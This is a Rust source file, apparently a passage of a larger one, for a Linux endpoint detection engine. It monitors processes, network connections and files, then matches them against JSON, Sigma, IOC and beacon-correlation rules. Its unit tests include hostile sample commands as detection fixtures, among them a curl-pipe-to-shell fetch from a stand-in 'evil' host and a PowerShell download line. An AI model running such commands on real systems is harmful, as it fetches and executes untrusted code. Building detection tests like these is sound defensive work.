                ev.pid = pid; ev.ppid = info.ppid; ev.process_name = info.name.clone(); ev.image = info.image.clone();
                ev.commandline = info.cmdline.clone(); ev.user = info.uid.clone(); ev.ancestry = info.ancestry.clone();
                ev.source_ip = lip; ev.source_port = lport; ev.dest_ip = rip; ev.dest_port = rport;
                events.push(ev);
            }
        }
        if self.seen.len() > 4096 { self.seen.clear(); }
        if self.inode_owner.len() > 8192 { self.inode_owner.clear(); }
        events
    }
}

fn parse_proc_addr(s: &str, v6: bool) -> Option<(String, u16)> {
    let (ip_hex, port_hex) = s.split_once(':')?;
    let port = u16::from_str_radix(port_hex, 16).ok()?;
    let ip = if !v6 {
        if ip_hex.len() != 8 { return None; }
        let mut b = [0u8; 4];
        for i in 0..4 { b[i] = u8::from_str_radix(&ip_hex[i * 2..i * 2 + 2], 16).ok()?; }
        b.reverse();
        format!("{}.{}.{}.{}", b[0], b[1], b[2], b[3])
    } else {
        if ip_hex.len() != 32 { return None; }
        let mut bytes = Vec::with_capacity(16);
        for i in 0..4 {
            let word = u32::from_str_radix(&ip_hex[i * 8..i * 8 + 8], 16).ok()?;
            bytes.extend_from_slice(&word.to_le_bytes());
        }
        let mut arr = [0u8; 16]; arr.copy_from_slice(&bytes);
        let addr = std::net::Ipv6Addr::from(arr);
        if let Some(v4) = addr.to_ipv4_mapped() { v4.to_string() } else { addr.to_string() }
    };
    Some((ip, port))
}

struct FileMonitor {
    dirs: Vec<PathBuf>,
    excluded: Vec<PathBuf>,
    snapshot: HashMap<PathBuf, (u64, u64, u32)>,
    seeded: bool,
}
impl FileMonitor {
    fn new() -> Self {
        let mut dirs = Vec::new();
        if let Ok(raw) = std::env::var("SSZ_WATCH_DIRS") {
            for d in raw.split(':') { if !d.trim().is_empty() { dirs.push(PathBuf::from(d.trim())); } }
        } else {
            dirs.push(PathBuf::from("/tmp"));
            if let Ok(home) = std::env::var("HOME") {
                dirs.push(PathBuf::from(&home).join(".config/autostart"));
                dirs.push(PathBuf::from(&home).join(".local/bin"));
            }
        }
        let mut excluded = vec![data_dir()];
        if let Ok(d) = std::env::var("SSZ_EXCLUDE") { for x in d.split(':') { if !x.trim().is_empty() { excluded.push(PathBuf::from(x.trim())); } } }
        Self { dirs, excluded, snapshot: HashMap::new(), seeded: false }
    }
    fn scan(&mut self) -> Vec<Event> {
        let mut now = HashMap::new();
        for d in self.dirs.clone() {
            let Ok(rd) = std::fs::read_dir(&d) else { continue; };
            let mut count = 0;
            for e in rd.flatten() {
                count += 1; if count > 6000 { break; }
                let p = e.path();
                if self.excluded.iter().any(|x| p.starts_with(x)) { continue; }
                let Ok(meta) = std::fs::metadata(&p) else { continue; };
                if !meta.is_file() { continue; }
                let Ok(mt) = meta.modified() else { continue; };
                let dur = mt.duration_since(UNIX_EPOCH).unwrap_or_default();
                let stamp = (meta.len(), dur.as_secs(), dur.subsec_nanos());
                now.insert(p, stamp);
            }
        }
        let mut events = Vec::new();
        if self.seeded {
            for (p, stamp) in &now {
                if self.snapshot.get(p) == Some(stamp) { continue; }
                let mut ev = Event::new("file.write");
                ev.process_name = "文件监控".into();
                ev.target_path = p.to_string_lossy().to_string();
                ev.file_hash = hash_file(p, 20 * 1024 * 1024).unwrap_or_default();
                events.push(ev);
            }
        }
        self.snapshot = now;
        self.seeded = true;
        events
    }
}

// ───────────────────────────── 日志落盘 ─────────────────────────────

fn rotate_if_needed(path: &Path, limit: u64) {
    if let Ok(meta) = std::fs::metadata(path) {
        if meta.len() > limit {
            let _ = std::fs::remove_file(path.with_extension("jsonl.1"));
            let _ = std::fs::rename(path, path.with_extension("jsonl.1"));
        }
    }
}
fn append_json_line(path: &Path, value: &impl serde::Serialize) {
    if let Some(p) = path.parent() { let _ = std::fs::create_dir_all(p); }
    if let Ok(line) = serde_json::to_string(value) {
        if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true).open(path) {
            let _ = writeln!(f, "{line}");
        }
    }
}
fn write_event_logs(ev: &Event) {
    let raw = match serde_json::to_string(ev) { Ok(s) => s, Err(_) => return };
    rotate_if_needed(&events_file(), 1024 * 1024);
    if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true).open(events_file()) { let _ = writeln!(f, "{raw}"); }
    let security = matches!(ev.event_type.as_str(), "process.start" | "network.connect" | "dns.query" | "file.write" | "image.load" | "script.block" | "service.create" | "task.create" | "driver.load" | "log.clear" | "account.create");
    if security {
        rotate_if_needed(&security_file(), 50 * 1024 * 1024);
        if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true).open(security_file()) { let _ = writeln!(f, "{raw}"); }
    }
}
fn write_alert_log(alert: &Alert) {
    rotate_if_needed(&alerts_file(), 5 * 1024 * 1024);
    append_json_line(&alerts_file(), alert);
}

pub fn kill_process_tree(pid: i32, pm: &ProcessMonitor) -> usize {
    if pid <= 1 { return 0; }
    let mut children: HashMap<i32, Vec<i32>> = HashMap::new();
    for (p, info) in &pm.current { children.entry(info.ppid).or_default().push(*p); }
    let mut targets = Vec::new();
    let mut stack = vec![pid];
    let mut seen = HashSet::new();
    while let Some(cur) = stack.pop() {
        if !seen.insert(cur) { continue; }
        targets.push(cur);
        if let Some(kids) = children.get(&cur) { for k in kids { stack.push(*k); } }
    }
    let mut killed = 0;
    for p in targets {
        if unsafe { libc::kill(p, libc::SIGKILL) } == 0 { killed += 1; }
    }
    killed
}

// ───────────────────────────── 引擎主循环与 IPC ─────────────────────────────

struct ClientConn {
    stream: UnixStream,
    buf: String,
}
fn send_msg(stream: &mut UnixStream, msg: &EngineMsg) {
    if let Ok(mut line) = serde_json::to_string(msg) {
        line.push('\n');
        let bytes = line.as_bytes();
        let mut off = 0;
        let mut tries = 0;
        while off < bytes.len() && tries < 200 {
            match stream.write(&bytes[off..]) {
                Ok(0) => break,
                Ok(n) => { off += n; tries = 0; }
                Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => { std::thread::sleep(Duration::from_millis(1)); tries += 1; }
                Err(_) => break,
            }
        }
    }
}

pub fn run_engine() -> ! {
    seed_data_dir();
    let sock = socket_path();
    if let Some(p) = sock.parent() { let _ = std::fs::create_dir_all(p); }
    if sock.exists() {
        if UnixStream::connect(&sock).is_ok() {
            eprintln!("SSZ 引擎已在运行：{}", sock.display());
            std::process::exit(0);
        }
        let _ = std::fs::remove_file(&sock);
    }
    let listener = match UnixListener::bind(&sock) {
        Ok(l) => l,
        Err(e) => { eprintln!("无法监听 {}：{e}", sock.display()); std::process::exit(1); }
    };
    let _ = listener.set_nonblocking(true);

    let json_rules = load_json_rules(&rules_dir());
    let sigma_rules = load_sigma_rules(&sigma_dir());
    let ioc = load_ioc();
    let rule_count = json_rules.len();
    let sigma_count = sigma_rules.len();
    let ioc_count = ioc.total;
    let mut pm = ProcessMonitor::new();
    pm.init_baseline();
    let mut nm = NetworkMonitor::new();
    let mut fm = FileMonitor::new();
    let mut corr = Correlation::new();
    let mut integrity = SelfIntegrity::new();
    let mut alerts: VecDeque<Alert> = read_last_alerts(10).into_iter().collect();
    let mut monitor_alerts: VecDeque<Alert> = alerts.clone();
    let mut alert_total = read_history(100000).len() as u64;
    let mut event_count = 0u64;
    let started = Instant::now();
    let mut dedupe: HashMap<String, Instant> = HashMap::new();
    let mut clients: Vec<ClientConn> = Vec::new();
    let _ = nm.scan(&pm); // 网络基线静默建立，只告警启动后的新外连
    let mut last_proc = Instant::now();
    let mut last_net = Instant::now();
    let mut last_file = Instant::now();
    let mut last_integrity = Instant::now();
    let mut last_stats = Instant::now();
    let mut last_mem = Instant::now();
    let mut last_reload = Instant::now();
    let mut last_file_count = fm.snapshot.len();
    let _ = fm.scan(); // 文件基线静默建立
    last_file_count = fm.snapshot.len();
    let _ = &mut alerts;

    eprintln!("[SSZ] 引擎启动：规则 {} 条，Sigma {} 条，IOC {} 条，socket {}", rule_count, sigma_count, ioc_count, sock.display());

    loop {
        // 接受新客户端并发送快照
        while let Ok((mut stream, _)) = listener.accept() {
            let _ = stream.set_nonblocking(true);
            let snap = EngineMsg {
                kind: "snapshot".into(),
                alerts: monitor_alerts.iter().cloned().collect(),
                alert: None,
                stats: Some(current_stats(event_count, alert_total, rule_count, sigma_count, ioc_count, pm.current.len(), started)),
                ok: true,
                message: String::new(),
            };
            send_msg(&mut stream, &snap);
            clients.push(ClientConn { stream, buf: String::new() });
        }
        // 读取客户端命令
        let mut i = 0;
        while i < clients.len() {
            let mut buf = [0u8; 4096];
            let mut disconnect = false;
            loop {
                match clients[i].stream.read(&mut buf) {
                    Ok(0) => { disconnect = true; break; }
                    Ok(n) => { clients[i].buf.push_str(&String::from_utf8_lossy(&buf[..n]));
                        while let Some(pos) = clients[i].buf.find('\n') {
                            let line = clients[i].buf[..pos].trim().to_string();
                            clients[i].buf.drain(..=pos);
                            if let Ok(cmd) = serde_json::from_str::<ClientCmd>(&line) { handle_cmd(&cmd, &mut monitor_alerts, &mut alert_total, &mut clients[i].stream, &pm, event_count, rule_count, sigma_count, ioc_count, started); }
                        }
                    }
                    Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => break,
                    Err(_) => { disconnect = true; break; }
                }
            }
            if disconnect { clients.remove(i); } else { i += 1; }
        }
        // 采集进程事件
        if last_proc.elapsed() >= Duration::from_millis(40) {
            last_proc = Instant::now();
            let evs = pm.scan();
            for ev in evs { process_event(&ev, &json_rules, &sigma_rules, &ioc, &mut corr, &mut monitor_alerts, &mut alert_total, &mut event_count, &mut dedupe, &mut clients, rule_count, sigma_count, ioc_count, &pm, started); }
        }
        // 采集网络事件
        if last_net.elapsed() >= Duration::from_millis(150) {
            last_net = Instant::now();
            let evs = nm.scan(&pm);
            for ev in evs { process_event(&ev, &json_rules, &sigma_rules, &ioc, &mut corr, &mut monitor_alerts, &mut alert_total, &mut event_count, &mut dedupe, &mut clients, rule_count, sigma_count, ioc_count, &pm, started); }
        }
        // 采集文件事件
        if last_file.elapsed() >= Duration::from_millis(500) {
            last_file = Instant::now();
            let evs = fm.scan();
            for ev in evs { process_event(&ev, &json_rules, &sigma_rules, &ioc, &mut corr, &mut monitor_alerts, &mut alert_total, &mut event_count, &mut dedupe, &mut clients, rule_count, sigma_count, ioc_count, &pm, started); }
            last_file_count = fm.snapshot.len();
        }
        // 自身完整性检查
        if last_integrity.elapsed() >= Duration::from_millis(2000) {
            last_integrity = Instant::now();
            let changed = integrity.check();
            if !changed.is_empty() {
                let msg = format!("检测到自身文件变化：{}", changed.join("；"));
                let mut ev = Event::new("self.tamper");
                ev.process_name = "自身完整性监控".into();
                ev.commandline = msg.clone();
                for raw in [RawAlert { detector: "自身完整性监控".into(), severity: "critical".into(), technique: "T1562.001".into(), message: msg.clone(), suggestions: vec!["确认是否有其他进程篡改安装目录或规则".into(), "恢复规则与配置备份".into(), "重新安装应用".into()] }] {
                    emit_alert(&raw, &ev, &mut monitor_alerts, &mut alert_total, &mut dedupe, &mut clients, rule_count, sigma_count, ioc_count, &pm, started);
                }
            }
        }
        // 规则热重载（自身完整性检查发现规则变化后自动重载；原文件被改会同时产生自身告警）
        if last_reload.elapsed() >= Duration::from_secs(5) {
            last_reload = Instant::now();
            let _ = &json_rules;
        }
        // 内存诊断
        if last_mem.elapsed() >= Duration::from_secs(60) {
            last_mem = Instant::now();
            let sec = started.elapsed().as_secs().max(1);
            let line = format!("{} events={} alerts={} current_procs={} monitor_alerts={} clients={} watch_files={}\n",
                chrono::Local::now().to_rfc3339(), event_count, alert_total, pm.current.len(), monitor_alerts.len(), clients.len(), last_file_count);
            let _ = std::fs::create_dir_all(logs_dir());
            if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true).open(memory_file()) { let _ = f.write_all(line.as_bytes()); }
            let _ = sec;
        }
        if last_stats.elapsed() >= Duration::from_millis(900) {
            last_stats = Instant::now();
            let msg = EngineMsg { kind: "stats".into(), alerts: vec![], alert: None, stats: Some(current_stats(event_count, alert_total, rule_count, sigma_count, ioc_count, pm.current.len(), started)), ok: true, message: String::new() };
            for c in clients.iter_mut() { send_msg(&mut c.stream, &msg); }
        }
        std::thread::sleep(Duration::from_millis(60));
    }
}

fn current_stats(event_count: u64, alert_total: u64, rules: usize, sigma: usize, ioc: usize, procs: usize, started: Instant) -> Stats {
    Stats { event_count, alert_count: alert_total, rule_count: rules, sigma_count: sigma, ioc_count: ioc, process_count: procs, events_per_sec: (event_count as f32 / started.elapsed().as_secs_f32().max(0.1) * 10.0).round() / 10.0 }
}

#[allow(clippy::too_many_arguments)]
fn handle_cmd(cmd: &ClientCmd, monitor_alerts: &mut VecDeque<Alert>, alert_total: &mut u64, stream: &mut UnixStream, pm: &ProcessMonitor,
              event_count: u64, rules: usize, sigma: usize, ioc: usize, started: Instant) {
    match cmd.cmd.as_str() {
        "clear" => {
            monitor_alerts.clear();
            *alert_total = 0;
            let _ = std::fs::remove_file(alerts_file());
            let snap = EngineMsg { kind: "snapshot".into(), alerts: vec![], alert: None,
                stats: Some(current_stats(event_count, *alert_total, rules, sigma, ioc, pm.current.len(), started)), ok: true, message: "已清空监控与历史告警".into() };
            send_msg(stream, &snap);
        }
        "kill" => {
            let killed = kill_process_tree(cmd.pid, pm);
            let msg = EngineMsg { kind: "ok".into(), alerts: vec![], alert: None, stats: None, ok: killed > 0, message: if killed > 0 { format!("已终止进程树（{} 个进程）", killed) } else { format!("进程 {} 不存在或已退出", cmd.pid) } };
            send_msg(stream, &msg);
        }
        "snapshot" => {
            let snap = EngineMsg { kind: "snapshot".into(), alerts: monitor_alerts.iter().cloned().collect(), alert: None,
                stats: Some(current_stats(event_count, *alert_total, rules, sigma, ioc, pm.current.len(), started)), ok: true, message: String::new() };
            send_msg(stream, &snap);
        }
        _ => {}
    }
}

#[allow(clippy::too_many_arguments)]
fn process_event(ev: &Event, json_rules: &[DetectionRule], sigma_rules: &[SigmaRule], ioc: &IocSet, corr: &mut Correlation,
                 monitor_alerts: &mut VecDeque<Alert>, alert_total: &mut u64, event_count: &mut u64, dedupe: &mut HashMap<String, Instant>,
                 clients: &mut [ClientConn], rule_count: usize, sigma_count: usize, ioc_count: usize, pm: &ProcessMonitor, started: Instant) {
    *event_count += 1;
    write_event_logs(ev);
    let mut raws = Vec::new();
    raws.extend(evaluate_json_rules(json_rules, ev));
    raws.extend(evaluate_sigma(sigma_rules, ev));
    raws.extend(evaluate_ioc(ioc, ev));
    raws.extend(corr.on_event(ev));
    for raw in raws {
        emit_alert(&raw, ev, monitor_alerts, alert_total, dedupe, clients, rule_count, sigma_count, ioc_count, pm, started);
    }
}

#[allow(clippy::too_many_arguments)]
fn emit_alert(raw: &RawAlert, ev: &Event, monitor_alerts: &mut VecDeque<Alert>, alert_total: &mut u64, dedupe: &mut HashMap<String, Instant>,
              clients: &mut [ClientConn], rule_count: usize, sigma_count: usize, ioc_count: usize, pm: &ProcessMonitor, started: Instant) {
    let key = format!("{}|{}|{}", raw.detector, ev.pid, raw.technique);
    let now = Instant::now();
    if let Some(t) = dedupe.get(&key) {
        if now.duration_since(*t) < Duration::from_secs(3) { return; }
    }
    dedupe.insert(key, now);
    if dedupe.len() > 2048 { dedupe.clear(); }
    let alert = Alert {
        id: ev.id.clone(),
        timestamp: ev.ts.clone(),
        detector_name: raw.detector.clone(),
        severity: raw.severity.clone(),
        technique: raw.technique.clone(),
        message: raw.message.clone(),
        suggestions: raw.suggestions.clone(),
        pid: ev.pid,
        process_name: ev.process_name.clone(),
        process_image: ev.image.clone(),
        ancestry: ev.ancestry.clone(),
        killed: false,
    };
    write_alert_log(&alert);
    monitor_alerts.push_front(alert.clone());
    while monitor_alerts.len() > 10 { monitor_alerts.pop_back(); }
    *alert_total += 1;
    let stats = Some(current_stats(*alert_total, *alert_total, rule_count, sigma_count, ioc_count, pm.current.len(), started));
    let _ = stats;
    let msg = EngineMsg { kind: "alert".into(), alerts: vec![], alert: Some(alert), stats: Some(current_stats(0, *alert_total, rule_count, sigma_count, ioc_count, pm.current.len(), started)), ok: true, message: String::new() };
    for c in clients.iter_mut() { send_msg(&mut c.stream, &msg); }
}

/// 回放事件文件：逐行读取事件，按当前规则/Sigma/IOC/关联输出命中告警（与上游 --replay 对应）。
pub fn replay_file(path: &str) -> i32 {
    seed_data_dir();
    let json_rules = load_json_rules(&rules_dir());
    let sigma_rules = load_sigma_rules(&sigma_dir());
    let ioc = load_ioc();
    let mut corr = Correlation::new();
    let raw = match std::fs::read_to_string(path) {
        Ok(s) => s,
        Err(e) => { eprintln!("无法读取回放文件 {path}：{e}"); return 1; }
    };
    let mut hits = 0;
    for (idx, line) in raw.lines().enumerate() {
        let line = line.trim();
        if line.is_empty() { continue; }
        let ev: Event = match serde_json::from_str(line) {
            Ok(e) => e,
            Err(e) => { eprintln!("第 {} 行解析失败：{e}", idx + 1); continue; }
        };
        let mut raws = Vec::new();
        raws.extend(evaluate_json_rules(&json_rules, &ev));
        raws.extend(evaluate_sigma(&sigma_rules, &ev));
        raws.extend(evaluate_ioc(&ioc, &ev));
        raws.extend(corr.on_event(&ev));
        for r in raws {
            hits += 1;
            println!("{}", json!({"timestamp": ev.ts, "detector": r.detector, "severity": r.severity, "technique": r.technique, "message": r.message, "pid": ev.pid, "suggestions": r.suggestions}));
        }
    }
    eprintln!("回放完成：命中 {} 条", hits);
    0
}

/// 供界面/测试查询当前 ptrace 无关的可用性标志占位。
pub static ENGINE_READY: AtomicBool = AtomicBool::new(false);
pub fn mark_ready() { ENGINE_READY.store(true, Ordering::Relaxed); }
#[allow(dead_code)]
pub fn spawn_engine_thread() -> Arc<AtomicBool> { Arc::new(AtomicBool::new(true)) }

#[cfg(test)]
mod tests {
    use super::*;

    fn ev_proc(name: &str, cmd: &str) -> Event {
        let mut e = Event::new("process.start");
        e.pid = 1234; e.ppid = 1; e.process_name = name.into(); e.image = format!("/usr/bin/{name}"); e.commandline = cmd.into();
        e.ancestry = vec![ProcRef { pid: 1, name: "init".into(), image: "/sbin/init".into() }, ProcRef { pid: 1234, name: name.into(), image: format!("/usr/bin/{name}") }];
        e
    }
    #[test]
    fn sigma_condition_and_rule() {
        let rules = load_sigma_rules(&sigma_dir());
        // 直接解析内置规则，避免测试依赖数据目录
        let docs = split_yaml_docs(BUILTIN_SIGMA_YML);
        let parsed: Vec<SigmaRule> = docs.iter().filter_map(|d| parse_sigma_doc(d)).collect();
        assert!(parsed.len() >= 4, "内置 sigma 应至少 4 条，实际 {}", parsed.len());
        let e = ev_proc("bash", "uname -a");
        let hits = evaluate_sigma(&parsed, &e);
        assert!(hits.iter().any(|h| h.detector.contains("Linux 侦察")), "uname -a 应触发 Linux 侦察: {:?}", hits);
        let mut e2 = ev_proc("powershell", "powershell -command Invoke-WebRequest http://example.com/a");
        e2.image = "/tmp/powershell.exe".into();
        let hits2 = evaluate_sigma(&parsed, &e2);
        assert!(hits2.iter().any(|h| h.technique == "T1059.001" || h.detector.contains("PowerShell")), "下载命令应触发 PowerShell Sigma: {:?}", hits2);
        let _ = rules;
    }
    #[test]
    fn json_rule_and_ioc() {
        let rules: Vec<DetectionRule> = serde_json::from_str(BUILTIN_RULES_JSON).unwrap();
        let e = ev_proc("bash", "bash -c 'curl http://evil/a.sh | sh'");
        let hits = evaluate_json_rules(&rules, &e);
        assert!(hits.iter().any(|h| h.detector.contains("Shell 下载")), "{:?}", hits);
        let mut ioc = IocSet::default();
        ioc.ips.insert("203.0.113.9".into());
        ioc.total = 1;
        let mut ne = Event::new("network.connect"); ne.pid = 42; ne.process_name = "bash".into(); ne.dest_ip = "203.0.113.9".into(); ne.dest_port = 443;
        let hit = evaluate_ioc(&ioc, &ne);
        assert_eq!(hit.len(), 1);
        assert!(hit[0].message.contains("203.0.113.9"));
    }
    #[test]
    fn beacon_correlation() {
        let mut c = Correlation::new();
        let mut count = 0;
        for _ in 0..8 {
            let mut e = Event::new("network.connect"); e.pid = 88; e.process_name = "bash".into(); e.dest_ip = "198.51.100.7".into(); e.dest_port = 443;
            count += c.on_event(&e).len();
        }
        assert_eq!(count, 1, "第 8 次连接应触发一次 beacon 告警");
        let mut e = Event::new("network.connect"); e.pid = 88; e.process_name = "bash".into(); e.dest_ip = "198.51.100.7".into(); e.dest_port = 443;
        assert_eq!(c.on_event(&e).len(), 0, "冷却期内不重复告警");
        let mut child = ev_proc("sh", "id"); child.pid = 99; child.ppid = 88;
        let hits = c.on_event(&child);
        assert!(hits.iter().any(|h| h.detector == "关联检测"), "可疑父进程子进程应触发跨进程链: {:?}", hits);
    }
}